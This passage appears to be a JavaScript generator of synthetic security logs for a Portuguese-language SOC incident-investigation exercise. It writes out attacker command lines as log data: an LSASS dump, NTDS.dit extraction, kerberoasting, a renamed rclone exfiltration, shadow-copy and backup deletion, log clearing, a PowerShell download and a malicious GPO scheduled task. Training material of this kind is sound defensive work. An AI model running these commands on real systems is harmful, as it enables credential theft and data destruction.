  const rows = []; const r = (t, host, user, sev, tac, tech, desc, file, cmd, act) => rows.push({ t, line: csvRow([iso(t), host, user, sev, tac, tech, desc, file, cmd, act]) });
  r(T(5, 2, 30, 11), A.pivot, 'jsilva', 'High', 'Credential Access', 'T1003.001', 'LSASS memory dump via comsvcs.dll MiniDump', 'rundll32.exe', 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 724 C:\\ProgramData\\Intel\\l.dmp full', 'Detected (policy: detect-only, grupo Logística)');
  r(T(5, 2, 31, 4), A.pivot, 'jsilva', 'Medium', 'Collection', 'T1560.001', 'Archive created in unusual path', '7z.exe', '7z.exe a -p******* C:\\ProgramData\\Intel\\l.7z C:\\ProgramData\\Intel\\l.dmp', 'Detected (monitor)');
  r(T(5, 2, 52, 28), A.pivot, 'jsilva', 'High', 'Credential Access', 'T1558.003', 'Kerberoasting: burst of RC4 service ticket requests', 'svchelper.exe', 'svchelper.exe kerberoast /nowrap /outfile:C:\\ProgramData\\Intel\\k.txt', 'Detected (monitor)');
  r(T(5, 3, 20, 11), 'dc01', 'adm.rcosta', 'Medium', 'Lateral Movement', 'T1021.002', 'Admin share logon from unusual workstation', 'services.exe', `logon type 3 from ${A.pivotIp} (workstation name ${A.box})`, 'Detected (monitor)');
  r(T(5, 3, 41, 33), 'dc01', 'adm.rcosta', 'High', 'Credential Access', 'T1003.003', 'NTDS.dit access via ntdsutil IFM', 'ntdsutil.exe', 'ntdsutil "ac i ntds" "ifm" "create full C:\\Windows\\Temp\\x" q q', 'Detected (monitor)');
  r(T(5, 22, 10, 2), 'fs01', 'adm.rcosta', 'High', 'Exfiltration', 'T1567.002', 'Rclone-like cloud sync binary (renamed)', 'svcsync.exe', 'svcsync.exe copy \\\\fs01\\Financeiro remote:bkp-fin --transfers 8 --bwlimit 80M -q', 'Detected (monitor)');
  r(T(5, 22, 9, 40), 'fs01', 'SYSTEM', 'Medium', 'Lateral Movement', 'T1569.002', 'Service created by remote admin tool (PSEXESVC-like)', 'svchelper.exe', 'svchelper.exe \\\\fs01 -s -d svcsync.exe', 'Detected (monitor)');
  r(T(5, 1, 22, 5), A.pivot, 'jsilva', 'Low', 'Command and Control', 'T1219', 'Remote access tool active (AnyDesk)', 'AnyDesk.exe', 'AnyDesk.exe --service', 'Detected (monitor)');
  // Ruído, incluindo Nessus no mesmo horário (quinta)
  for (let i = 0; i < 10; i++) { const t = T(5, 2, int(0, 59), int(0, 59)); r(t, pick(['fs01', 'fs02', 'erp-db01', 'dc02', 'wks-log-0090']), 'svc_nessus', 'Medium', 'Credential Access', 'T1003', 'Credential-access heuristics on security agent (likely false positive)', 'nessus-agent.exe', 'nessus-agent.exe --scan-local', 'Detected (monitor)'); }
  for (let i = 0; i < 8; i++) { const t = T(5, int(8, 18), int(0, 59), int(0, 59)); r(t, wk(), pick(USERS), pick(['Low', 'Informational']), 'Execution', 'T1204', pick(['Macro-enabled Office document opened', 'Potentially unwanted program: uTorrent', 'Packed executable (UPX)']), 'EXCEL.EXE', 'EXCEL.EXE planilha.xlsm', 'Detected (monitor)'); }
  return render(h, rows, { pre: 'timestamp,hostname,user,severity,tactic,technique,description,filename,cmdline,action' });
});

add('d3-kerberos', 3, 'Splunk (wineventlog)', 'Kerberos e logons no dc01 (05/11 02:00 a 04:00)', 'core', [
  'index=wineventlog host=dc01 earliest=11/05:02:00 latest=11/05:04:00 (EventCode IN (4768,4769,4624,4672))',
], (h) => {
  const o = [];
  const spns = ['svc_backup', 'svc_sql', 'svc_sccm', 'svc_wms', 'svc_print', 'svc_ftp', 'svc_iis', 'svc_exchsync', 'svc_nessus'];
  spns.forEach((s, i) => o.push(spl(T(5, 2, 52, 30 + i, int(0, 999)), 'dc01', 'WinEventLog:Security', { EventCode: 4769, Account_Name: 'jsilva@ATLANTICA.LOCAL', Service_Name: s, Ticket_Encryption_Type: '0x17', Client_Address: '::ffff:' + A.pivotIp, Status: '0x0' })));
  for (let i = 0; i < 45; i++) { const t = T(5, 2, 0) + Math.floor(R() * 2 * 3600000); o.push(spl(t, 'dc01', 'WinEventLog:Security', { EventCode: 4769, Account_Name: pick(USERS) + '@ATLANTICA.LOCAL', Service_Name: pick(['dc01$', 'fs01$', 'erp-db01$', 'wks-log-0090$', 'cifs/fs02']), Ticket_Encryption_Type: '0x12', Client_Address: '::ffff:' + wkIp(), Status: '0x0' })); }
  for (let i = 0; i < 14; i++) { const t = T(5, 2, 0) + Math.floor(R() * 2 * 3600000); o.push(spl(t, 'dc01', 'WinEventLog:Security', { EventCode: 4624, Logon_Type: 3, Account_Name: 'svc_nessus', Source_Network_Address: '10.20.9.5', Workstation_Name: 'NESSUS01', Authentication_Package: 'NTLM' })); }
  o.push(spl(T(5, 3, 20, 11), 'dc01', 'WinEventLog:Security', { EventCode: 4624, Logon_Type: 3, Account_Name: 'adm.rcosta', Source_Network_Address: A.pivotIp, Workstation_Name: A.box, Logon_Process: 'NtLmSsp', Authentication_Package: 'NTLM', Key_Length: 0 }));
  o.push(spl(T(5, 3, 20, 11, 40), 'dc01', 'WinEventLog:Security', { EventCode: 4672, Account_Name: 'adm.rcosta', Privileges: 'SeDebugPrivilege SeBackupPrivilege SeRestorePrivilege' }));
  o.push(spl(T(4, 9, 3, 2), 'dc01', 'WinEventLog:Security', { EventCode: 4624, Logon_Type: 3, Account_Name: 'adm.rcosta', Source_Network_Address: '10.20.30.7', Workstation_Name: 'wks-ti-0007', Authentication_Package: 'Kerberos', note: 'último logon normal do usuário' }));
  return render(h, o);
});

add('d3-egress', 3, 'Splunk (network)', 'FortiGate: maiores volumes de saída (05/11 20:00 a 06/11 06:00)', 'core', [
  'index=network sourcetype=fgt_traffic srcip=10.20.0.0/16 NOT dstip=10.20.0.0/16 earliest=11/05:20:00 latest=11/06:06:00 | amostra de fluxos',
], (h) => {
  const o = []; const GB = 1024 ** 3; let tot = 0;
  const f = (t, src, dst, dp, sent, rcvd, pol) => o.push(raw(t, `date=${dstamp(t)} time=${tstamp(t)} devname=fw-edge01 srcip=${src} dstip=${dst} dstport=${dp} proto=6 action=accept policy="${pol}" sentbyte=${sent} rcvdbyte=${rcvd} app="${dp === 443 ? 'HTTPS.BROWSER' : 'tcp/' + dp}"`));
  // Exfiltração 22:10 a 00:50 (≈ 48 GB)
  for (let t = T(5, 22, 12); t <= T(6, 0, 52); t += 10 * 60000) { const b = Math.floor(2.73 * GB * (0.85 + R() * 0.3)); tot += b; f(t, '10.20.2.20', A.exfil, 443, b, int(40000, 220000), 'Servidores-Out'); }
  // Backup legítimo para a nuvem (01:00 diário)
  for (let t = T(6, 1, 2); t <= T(6, 1, 50); t += 10 * 60000) f(t, '10.20.4.40', '203.0.113.150', 443, Math.floor(6 * GB * (0.7 + R() * 0.6)), int(30000, 90000), 'Backup-Cloud');
  for (let i = 0; i < 18; i++) f(T(5, int(20, 23), int(0, 59), int(0, 59)), pick(['10.20.5.14', '10.20.3.30', '10.20.30.44']), pick(['203.0.113.50', '203.0.113.61', '203.0.113.77']), 443, int(100000, 40000000), int(50000, 4000000), pick(['Vendor-WMS', 'Servidores-Out']));
  return render(h, o, { post: `Soma de bytes enviados de fs01 para ${A.exfil}: aprox. ${(tot / GB).toFixed(1)} GB. Histórico de 90 dias: nenhum tráfego anterior para esse destino.` });
});

add('d3-qradar-offenses', 3, 'IBM QRadar', 'Offenses abertas em 05/11 e madrugada de 06/11', 'clue-b', [
  'QRadar > Offenses | Intervalo: 05/11 00:00 a 06/11 06:00 | Inclui fechadas',
], (h) => {
  const rows = [
    '1041  | Grande volume de dados enviados para a internet                           | 8   | 10.20.2.20 > 198.51.100.200 | 06/11 00:22 | 94      | ABERTA (aguardando análise)',
    '1042  | Grande volume de dados enviados para a internet                           | 6   | 10.20.4.40 > 203.0.113.150  | 06/11 01:10 | 18      | FECHADA: destino conhecido (Backup-Cloud)',
    '1043  | Rajada de tickets Kerberos RC4 (possível Kerberoasting)                   | 5   | wks-log-0231              | 05/11 02:53 | 9       | ABERTA',
    '1044  | Logon de admin de domínio a partir de estação incomum                     | 6   | adm.rcosta / 10.20.30.231 | 05/11 03:20 | 2       | ABERTA',
    '1045  | Port scan + falhas de login a partir de host interno                      | 3   | 10.20.9.5 (nessus01)      | 05/11 01:00 | 11120   | FECHADA (whitelist do scanner)',
    '1046  | Dump de credenciais (LSASS) detectado pelo EDR                            | 7   | wks-log-0231              | 05/11 02:30 | 1       | ABERTA',
  ];
  return render(h, rows.map((x, i) => raw(i, x)), { pre: 'ID    | Descrição                                                                 | Mag | Origem                      | Início      | Eventos | Status' });
});

add('d3-sccm-powershell', 3, 'Splunk (wineventlog)', 'PowerShell codificado executado por svc_sccm (03/11, terça)', 'noise', [
  'index=wineventlog EventCode=4688 Account_Name=svc_sccm Command_Line="*-Enc*" earliest=11/03 latest=11/04 | amostra',
], (h) => {
  const o = []; const enc = Buffer.from('Get-HotFix | Out-File C:\\Windows\\Temp\\hf.txt', 'utf16le').toString('base64');
  for (let i = 0; i < 24; i++) { const t = T(3, int(20, 23), int(0, 59), int(0, 59)); o.push(spl(t, wk(), 'WinEventLog:Security', { EventCode: 4688, Account_Name: 'svc_sccm', New_Process_Name: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', Creator_Process_Name: 'C:\\Windows\\CCM\\CcmExec.exe', Command_Line: 'powershell.exe -NoP -NonI -W Hidden -Enc ' + enc })); }
  return render(h, o, { post: 'Decodificação do payload: Get-HotFix | Out-File C:\\Windows\\Temp\\hf.txt (inventário de patches).' });
});

// ---------------------------------------------------------------- DIA 4
add('d4-veeam', 4, 'Splunk (backup + network)', 'Veeam B&R (veeam01): atividade em 06/11 de 01:00 a 02:30', 'core', [
  'index=backup host=veeam01 earliest=11/05:23:00 latest=11/06:02:30 | + index=network dstip=10.20.4.40',
], (h) => {
  const o = []; const V = (t, lvl, msg) => o.push(raw(t, `[${new Date(t).toISOString().slice(8, 10)}.11.2026 ${tstamp(t)}] <${pad(int(1, 20))}> ${lvl} ${msg}`));
  V(T(6, 1, 0, 3), 'Info ', '[JobManager] Job "Backup-FS01-Diario" started by schedule (svc_backup@veeam01)');
  V(T(6, 1, 0, 40), 'Info ', '[JobManager] Job "Copy-Cloud-Offsite" started by schedule');
  o.push(raw(T(6, 1, 25, 2), `date=2026-11-06 time=01:25:02 devname=fw-int01 srcip=${A.pivotIp} dstip=10.20.4.40 dstport=9401 proto=6 action=accept policy="Interno-Servidores"`));
  V(T(6, 1, 25, 44), 'Warn ', `[Veeam.Backup.Service] Request without authentication from ${A.pivotIp}: method=GetCredentialsRecord (serviço sem patch para CVE-2023-27532)`);
  V(T(6, 1, 31, 12), 'Info ', `[Console] User ATLANTICA\\svc_backup logged in from ${A.pivotIp} (RDP-less remote console)`);
  V(T(6, 1, 33, 5), 'Info ', '[JobManager] Job "Backup-FS01-Diario" disabled');
  V(T(6, 1, 35, 18), 'Info ', '[JobManager] Job "Backup-ERP-DB" deleted');
  V(T(6, 1, 38, 2), 'Warn ', '[Repository] Repository "Repo-Primary" removed from configuration');
  V(T(6, 1, 41, 50), 'Warn ', '[Backup] Backup "Backup-ERP-DB" deleted from disk (42 restore points)');
  V(T(6, 1, 43, 30), 'Warn ', '[Backup] Backup "Backup-FS01-Diario" deleted from disk (31 restore points)');
  V(T(6, 1, 44, 8), 'Info ', '[JobManager] Job "Copy-Cloud-Offsite" stopped by user svc_backup (last successful copy: 05/11 01:52)');
  V(T(6, 1, 46, 21), 'Warn ', '[Credentials] Credentials record "S3-offsite" removed');
  V(T(6, 1, 47, 0), 'Info ', 'Immutable bucket "veeam-offsite-immutable" untouched (object lock 14 dias); acesso à chave perdido no Veeam');
  // normal (dias anteriores)
  V(T(5, 1, 0, 2), 'Info ', '[JobManager] Job "Backup-FS01-Diario" started by schedule (svc_backup@veeam01)');
  V(T(5, 3, 14, 40), 'Info ', '[JobManager] Job "Backup-FS01-Diario" finished: Success');
  V(T(5, 3, 40, 12), 'Info ', '[JobManager] Job "Backup-ERP-DB" finished: Success');
  return render(h, o);
});

add('d4-falcon-destruct', 4, 'CrowdStrike Falcon', 'Detecções de 06/11 (madrugada): destruição de recuperação e adulteração do EDR', 'core', [
  'Falcon > Endpoint detections > Export CSV', 'Janela: 2026-11-06 00:00 a 2026-11-06 12:00', 'Colunas: timestamp,hostname,user,severity,tactic,technique,description,filename,cmdline,action',
], (h) => {
  const rows = []; const r = (t, host, user, sev, tac, tech, desc, file, cmd, act) => rows.push({ t, line: csvRow([iso(t), host, user, sev, tac, tech, desc, file, cmd, act]) });
  r(T(6, 2, 18, 4), 'fs01', 'SYSTEM', 'High', 'Impact', 'T1490', 'Shadow copy deletion', 'vssadmin.exe', 'vssadmin.exe delete shadows /all /quiet', 'Detected');
  r(T(6, 2, 19, 31), 'erp-db01', 'SYSTEM', 'High', 'Impact', 'T1490', 'Shadow copy deletion', 'vssadmin.exe', 'vssadmin.exe delete shadows /all /quiet', 'Detected');
  r(T(6, 2, 20, 12), 'fs02', 'SYSTEM', 'High', 'Impact', 'T1490', 'Shadow copy deletion', 'vssadmin.exe', 'vssadmin.exe delete shadows /all /quiet', 'Detected');
  r(T(6, 2, 21, 40), 'fs01', 'SYSTEM', 'High', 'Impact', 'T1490', 'Backup catalog deletion', 'wbadmin.exe', 'wbadmin delete catalog -quiet', 'Detected');
  r(T(6, 2, 22, 5), 'fs01', 'SYSTEM', 'High', 'Defense Evasion', 'T1562.001', 'Sensor tampering attempt: service stop blocked', 'sc.exe', 'sc stop CSFalconService', 'Blocked (tamper protection)');
  r(T(6, 2, 22, 40), 'erp-db01', 'SYSTEM', 'Medium', 'Impact', 'T1490', 'Boot recovery disabled', 'bcdedit.exe', 'bcdedit /set {default} recoveryenabled no', 'Detected');
  r(T(6, 2, 24, 3), 'dc01', 'adm.rcosta', 'Medium', 'Defense Evasion', 'T1070.001', 'Event log cleared', 'wevtutil.exe', 'wevtutil cl Security', 'Detected');
  r(T(6, 2, 47, 55), 'dc01', 'adm.rcosta', 'High', 'Persistence', 'T1484.001', 'Group Policy modification with executable in SYSVOL', 'upd.exe', 'copy upd.exe \\\\atlantica.local\\SYSVOL\\atlantica.local\\scripts\\', 'Detected (arquivo sem reputação, hash: ' + hex(64).slice(0, 16) + '...)');
  r(T(6, 1, 22, 31), A.pivot, 'jsilva', 'Low', 'Command and Control', 'T1219', 'Remote access tool active (AnyDesk)', 'AnyDesk.exe', 'AnyDesk.exe --service', 'Detected (monitor)');
  for (let i = 0; i < 8; i++) { const t = T(6, int(6, 11), int(0, 59), int(0, 59)); r(t, wk(), pick(USERS), 'Low', 'Execution', 'T1204', pick(['Macro-enabled Office document opened', 'Packed executable (UPX)', 'Potentially unwanted program: uTorrent']), 'EXCEL.EXE', 'EXCEL.EXE planilha.xlsm', 'Detected (monitor)'); }
  return render(h, rows, { pre: 'timestamp,hostname,user,severity,tactic,technique,description,filename,cmdline,action' });
});

add('d4-gpo', 4, 'Splunk (wineventlog)', 'Active Directory: alterações de GPO e arquivos no SYSVOL (06/11)', 'core', [
  'index=wineventlog host=dc01 earliest=11/03 latest=11/06:06:00 (EventCode IN (5136,5137,5141,5145)) | amostra',
], (h) => {
  const o = []; const D = (t, code, f) => o.push(spl(t, 'dc01', 'WinEventLog:Security', { EventCode: code, ...f }));
  // Mudança legítima anterior (janela de mudança)
  D(T(3, 15, 2, 11), 5136, { Account_Name: 'adm.lmoura', Object_DN: 'CN={6AC1786C-016F-11D2-945F-00C04fB984F9},CN=Policies,CN=System,DC=atlantica,DC=local', Attribute: 'versionNumber', note: 'Change CHG-20114: papel de parede corporativo' });
  // Atividade do atacante com a conta adm.rcosta
  D(T(6, 2, 38, 12), 5137, { Account_Name: 'adm.rcosta', Source: A.pivotIp, Object_Class: 'groupPolicyContainer', Object_DN: 'CN={E3D91A52-7A2B-4C8F-9C61-0B7E2C3A55D1},CN=Policies,CN=System,DC=atlantica,DC=local', displayName: 'Windows Update Policy' });
  D(T(6, 2, 40, 3), 5136, { Account_Name: 'adm.rcosta', Source: A.pivotIp, Object_DN: 'DC=atlantica,DC=local', Attribute: 'gPLink', Operation: 'Value Added', Value: '[LDAP://CN={E3D91A52-7A2B-4C8F-9C61-0B7E2C3A55D1},CN=Policies,CN=System,DC=atlantica,DC=local;0]' });
  D(T(6, 2, 47, 50), 5145, { Account_Name: 'adm.rcosta', Share_Name: '\\\\*\\SYSVOL', Relative_Target_Name: 'atlantica.local\\scripts\\upd.exe', Access: 'WriteData', Source_Address: A.pivotIp });
  D(T(6, 2, 48, 30), 5145, { Account_Name: 'adm.rcosta', Share_Name: '\\\\*\\SYSVOL', Relative_Target_Name: 'atlantica.local\\Policies\\{E3D91A52-7A2B-4C8F-9C61-0B7E2C3A55D1}\\Machine\\Preferences\\ScheduledTasks\\ScheduledTasks.xml', Access: 'WriteData', Source_Address: A.pivotIp });
  D(T(6, 2, 24, 3), 1102, { Account_Name: 'adm.rcosta', note: 'The audit log was cleared (Security)' });
  for (let i = 0; i < 12; i++) D(T(int(3, 5), int(8, 17), int(0, 59)), 5145, { Account_Name: pick(USERS), Share_Name: '\\\\*\\SYSVOL', Relative_Target_Name: 'atlantica.local\\Policies\\{31B2F340-016D-11D2-945F-00C04FB984F9}\\gpt.ini', Access: 'ReadData', Source_Address: wkIp() });
  const post = [
    'Apêndice — conteúdo de ScheduledTasks.xml (Falcon: file content preview):',
    '<?xml version="1.0" encoding="utf-8"?>',
    '<ScheduledTasks><TaskV2 name="WindowsUpdateSvc" runAs="NT AUTHORITY\\System">',
    '  <Properties action="C" name="WindowsUpdateSvc" runAs="NT AUTHORITY\\System" logonType="S4U">',
    '    <Task><Triggers><TimeTrigger><StartBoundary>2026-11-07T03:00:00</StartBoundary><Enabled>true</Enabled></TimeTrigger></Triggers>',
    '    <Actions><Exec><Command>\\\\atlantica.local\\SYSVOL\\atlantica.local\\scripts\\upd.exe</Command><Arguments>--all --silent</Arguments></Exec></Actions></Task>',
    '  </Properties></TaskV2></ScheduledTasks>',
  ].join('\n');
  return render(h, o, { post });
});

add('d4-qradar-offenses', 4, 'IBM QRadar', 'Offenses de 06/11', 'clue-b', [
  'QRadar > Offenses | Intervalo: 06/11 00:00 a 12:00 | Inclui fechadas',
  'Lacuna conhecida: o log source do Veeam B&R NÃO está integrado ao QRadar (apenas ao Splunk).',
], (h) => {
  const rows = [
    '1051  | Alteração de GPO fora da janela de mudança por conta privilegiada          | 7   | adm.rcosta / 10.20.30.231 | 06/11 02:40 | 6       | ABERTA',
    '1052  | Exclusão de shadow copies em múltiplos servidores                          | 8   | fs01, fs02, erp-db01      | 06/11 02:18 | 5       | ABERTA',
    '1053  | Tentativa de adulteração do sensor EDR bloqueada                           | 6   | fs01                      | 06/11 02:22 | 1       | ABERTA',
    '1054  | Log de segurança do controlador de domínio limpo                           | 7   | dc01                      | 06/11 02:24 | 1       | ABERTA',
    '1055  | Comunicação com pool de mineração de criptomoedas (cont.)                   | 7   | 10.20.5.14                | 03/11 14:03 | 4210    | ABERTA (atribuída; erradicação em andamento)',
  ];
  return render(h, rows.map((x, i) => raw(i, x)), { pre: 'ID    | Descrição                                                                  | Mag | Origem                    | Início      | Eventos | Status' });
});

// ---------------------------------------------------------------- Formatos mais próximos do real
add('d2-falcon-json', 2, 'CrowdStrike Falcon', 'Event search (JSON bruto): wks-log-0231, 03/11 02:15 a 02:50', 'core', [
  'Falcon > Investigate > Event search | ComputerName=WKS-LOG-0231 | 2026-11-03 02:15 a 02:50 | formato: JSON (um evento por linha)',
  'Campos principais: event_simpleName, UserName, ImageFileName, CommandLine, ParentBaseFileName, SHA256HashData, RemoteAddressIP4',
], (h) => {
  const o = []; const aid = 'a1b2c3d4e5f60718293a4b5c6d7e8f90';
  const ev = (t, name, f) => o.push(raw(t, JSON.stringify({ aid, ComputerName: 'WKS-LOG-0231', timestamp: String(t + 3 * 3600000), event_simpleName: name, ...f })));
  const vol = '\\Device\\HarddiskVolume3';
  const pr = (t, img, cmd, parent, user = 'jsilva') => ev(t, 'ProcessRollup2', { UserName: user, ImageFileName: vol + img, CommandLine: cmd, ParentBaseFileName: parent, SHA256HashData: hex(64), TargetProcessId_decimal: String(int(2000, 9000)), ProcessStartTime_decimal: String((t + 3 * 3600000) / 1000) });
  ev(T(3, 2, 19, 13), 'UserLogon', { UserName: 'jsilva', LogonType_decimal: '10', RemoteAddressIP4: '10.99.0.14', LogonDomain: 'ATLANTICA' });
  pr(T(3, 2, 23, 5), '\\Windows\\System32\\whoami.exe', 'whoami /all', 'cmd.exe');
  pr(T(3, 2, 24, 29), '\\Windows\\System32\\nltest.exe', 'nltest /dclist:atlantica.local', 'cmd.exe');
  pr(T(3, 2, 25, 0), '\\Windows\\System32\\net.exe', 'net group "Domain Admins" /domain', 'cmd.exe');
  pr(T(3, 2, 25, 38), '\\Windows\\System32\\net.exe', 'net group "Enterprise Admins" /domain', 'cmd.exe');
  pr(T(3, 2, 31, 8), '\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell -ep bypass -c "iwr http://192.0.2.45/a.zip -OutFile C:\\Users\\Public\\a.zip"', 'cmd.exe');
  ev(T(3, 2, 31, 9), 'NetworkConnectIP4', { UserName: 'jsilva', ContextBaseFileName: 'powershell.exe', RemoteAddressIP4: A.c2, RemotePort: '80', LocalAddressIP4: A.pivotIp, Protocol: '6' });
  ev(T(3, 2, 31, 12), 'NewExecutableWritten', { UserName: 'jsilva', TargetFileName: vol + '\\Users\\Public\\a.zip', SHA256HashData: hex(64) });
  pr(T(3, 2, 34, 50), '\\ProgramData\\Intel\\ntupd.exe', 'ntupd.exe -f "(objectcategory=person)" -csv', 'cmd.exe');
  pr(T(3, 2, 41, 17), '\\ProgramData\\Intel\\svchelper.exe', 'svchelper.exe -c All --zipfilename c.zip', 'cmd.exe');
  ev(T(3, 2, 47, 3), 'NetworkConnectIP4', { UserName: 'jsilva', ContextBaseFileName: 'svchelper.exe', RemoteAddressIP4: '10.20.1.10', RemotePort: '389', LocalAddressIP4: A.pivotIp, Protocol: '6' });
  // Legítimo: dono da máquina em outro horário, e eventos de outros usuários
  ev(T(3, 8, 5, 40), 'UserLogon', { UserName: 'rsouza', LogonType_decimal: '2', RemoteAddressIP4: '', LogonDomain: 'ATLANTICA' });
  pr(T(3, 8, 6, 2), '\\Program Files\\Armazena\\wms-client.exe', '"C:\\Program Files\\Armazena\\wms-client.exe"', 'explorer.exe', 'rsouza');
  return render(h, o);
});

add('d3-qradar-events', 3, 'IBM QRadar', 'Eventos brutos (LEEF/CEF) das offenses 1041 e 1044', 'clue-b', [
  'QRadar > Log Activity > filtro por offense | formato do payload bruto (LEEF 2.0 e CEF)', 'Offenses: 1044 (admin de domínio de origem incomum) e 1041 (volume de saída)',
], (h) => {
  const o = []; const lt = (t) => new Date(t).toISOString().replace('T', ' ').slice(0, 19);
  o.push(raw(T(5, 3, 20, 11), `LEEF:2.0|Microsoft|Windows Security|N/A|4624|^|devTime=${lt(T(5, 3, 20, 11))}^devTimeFormat=yyyy-MM-dd HH:mm:ss^cat=Logon^usrName=adm.rcosta^src=${A.pivotIp}^dst=10.20.1.10^logonType=3^authPackage=NTLM^workstation=${A.box}^identHostName=dc01`));
  o.push(raw(T(5, 3, 20, 12), `LEEF:2.0|Microsoft|Windows Security|N/A|4672|^|devTime=${lt(T(5, 3, 20, 12))}^devTimeFormat=yyyy-MM-dd HH:mm:ss^cat=Special Logon^usrName=adm.rcosta^identHostName=dc01^privileges=SeDebugPrivilege SeBackupPrivilege`));
  o.push(raw(T(4, 9, 3, 2), `LEEF:2.0|Microsoft|Windows Security|N/A|4624|^|devTime=${lt(T(4, 9, 3, 2))}^devTimeFormat=yyyy-MM-dd HH:mm:ss^cat=Logon^usrName=adm.rcosta^src=10.20.30.7^dst=10.20.1.10^logonType=3^authPackage=Kerberos^workstation=wks-ti-0007^identHostName=dc01`));
  for (let t = T(5, 22, 12), i = 0; i < 6; i++, t += 10 * 60000) o.push(raw(t, `CEF:0|Fortinet|FortiGate|7.2.4|00013|traffic:forward accept|3|rt=${lt(t)} src=10.20.2.20 spt=${int(40000, 60000)} dst=${A.exfil} dpt=443 proto=6 out=${int(2400, 3000)}000000 in=${int(80, 200)}000 deviceExternalId=fw-edge01 cs1=Servidores-Out cs1Label=policy`));
  o.push(raw(T(6, 1, 10, 0), `CEF:0|Fortinet|FortiGate|7.2.4|00013|traffic:forward accept|3|rt=${lt(T(6, 1, 10))} src=10.20.4.40 spt=51044 dst=203.0.113.150 dpt=443 proto=6 out=6100000000 in=88000 deviceExternalId=fw-edge01 cs1=Backup-Cloud cs1Label=policy`));
  return render(h, o);
});

add('d3-splunk-hunt', 3, 'Splunk (wineventlog)', 'Buscas de caça (hunting) e resultados: origens raras e horários de admin', 'clue-b', [
  'Buscas executadas pelo time de threat hunting em 06/11. Resultados em texto (tabela exportada).',
], () => [
  '# Busca 1: origens de RDP raras (4624 tipo 10), 30 dias',
  '# index=wineventlog EventCode=4624 Logon_Type=10 earliest=-30d | stats count dc(Account_Name) as contas values(Account_Name) as usuarios by Source_Network_Address | sort count | head 8',
  '',
  'Source_Network_Address   count   contas   usuarios',
  '10.99.0.14               1       1        jsilva',
  '10.99.0.88               3       1        cbarros',
  '10.99.0.131              5       1        tlima',
  '10.20.30.7               41      1        adm.rcosta',
  '10.99.0.20               88      2        agomes,fcarvalho',
  '10.99.0.45               140     1        mfernandes',
  '',
  '# Busca 2: logons de adm.rcosta fora de 07:00-19:00, 30 dias',
  '# index=wineventlog EventCode=4624 Account_Name=adm.rcosta | eval h=strftime(_time,"%H") | where h<7 OR h>19 | table _time host Source_Network_Address Workstation_Name Authentication_Package',
  '',
  '_time                         host   Source_Network_Address   Workstation_Name   Authentication_Package',
  '2026-11-05T03:20:11.000-03:00 dc01   10.20.30.231             DESKTOP-9QX2T1L    NTLM',
  '2026-11-06T02:38:12.000-03:00 dc01   10.20.30.231             DESKTOP-9QX2T1L    NTLM',
  '',
  '# Busca 3: contas de usuário que consultaram SPNs com RC4 (0x17) em menos de 60 s',
  '# index=wineventlog EventCode=4769 Ticket_Encryption_Type=0x17 | bucket _time span=1m | stats dc(Service_Name) as spns by _time Account_Name | where spns>5',
  '',
  '_time                  Account_Name              spns',
  '2026-11-05 02:52:00    jsilva@ATLANTICA.LOCAL    9',
  '',
  'Observação: 10.99.0.0/24 é o pool de VPN. O usuário jsilva só tem 1 logon RDP vindo da VPN em 30 dias.',
].join('\n'));

add('d3-pentest-fw', 3, 'Splunk (network)', 'FortiGate: varredura de IP externo 192.0.2.150 (04/11, 14h a 19h)', 'noise', [
  'index=network srcip=192.0.2.150 earliest=11/04:14:00 latest=11/04:19:30 | amostra de 36 de 2.840 eventos',
], (h) => {
  const o = [];
  for (let i = 0; i < 36; i++) { const t = T(4, 14, 0) + Math.floor(R() * 5 * 3600000); const dp = pick([21, 22, 25, 80, 443, 3389, 8080, 8443]); const dst = pick(['203.0.113.10', '203.0.113.11', '203.0.113.12', '203.0.113.13', '203.0.113.14']); o.push(raw(t, `date=${dstamp(t)} time=${tstamp(t)} devname=fw-edge01 srcip=192.0.2.150 dstip=${dst} dstport=${dp} proto=6 action=${dp === 443 && dst === '203.0.113.10' ? 'accept' : 'deny'} policy="${dp === 443 && dst === '203.0.113.10' ? 'Publicacao-VPN' : 'Deny-Inbound'}"`)); }
  return render(h, o, { post: 'Resumo: 2.791 negados e 49 aceitos, todos HTTPS para 203.0.113.10 (página de login). Nenhuma requisição ao endpoint /oauth/idp e nenhum SessionId reutilizado.' });
});

// Pista falsa: agente de CRM legítimo que parece beacon de C2 (só mostra a verdade quem olha a data da primeira ocorrência).
add('d2-beacon-dns', 2, 'Splunk (proxy)', 'Proxy: conexões periódicas de wks-com-0066 para crm-sync.salesportal.example (resumo por hora)', 'noise', [
  'index=proxy host=px01 src=10.20.31.66 dest_domain=crm-sync.salesportal.example earliest=10/15 latest=11/04:08:00 | bin _time span=1h | stats count avg(interval) sum(bytes_out)',
], (h) => {
  const Rb = rng(424242); const o = [];
  for (let t = Date.UTC(2026, 9, 15, 9, 0); t < Date.UTC(2026, 10, 4, 8, 0); t += 3600000) {
    const hr = new Date(t).getUTCHours(); const cnt = hr >= 7 && hr <= 20 ? 58 + Math.floor(Rb() * 5) : 54 + Math.floor(Rb() * 4);
    o.push(spl(t, 'px01', 'proxy:beacon_summary', { src: '10.20.31.66', host: 'wks-com-0066', user: 'tlemos', dest_domain: 'crm-sync.salesportal.example', dest_ip: '203.0.113.88', method: 'POST', count: cnt, avg_interval_s: 60 + Math.floor(Rb() * 4), bytes_out: 412 * cnt, ua: 'SalesPortal-Agent/2.4', process: 'SalesPortalSync.exe', signer: 'SalesPortal Inc', tls_issuer: 'DigiCert' }));
  }
  return render(h, o, { post: 'Nota: resumo agregado por hora (uma linha por hora). Primeira ocorrência na janela: 15/10 09:00.' });
});

module.exports = { docs };
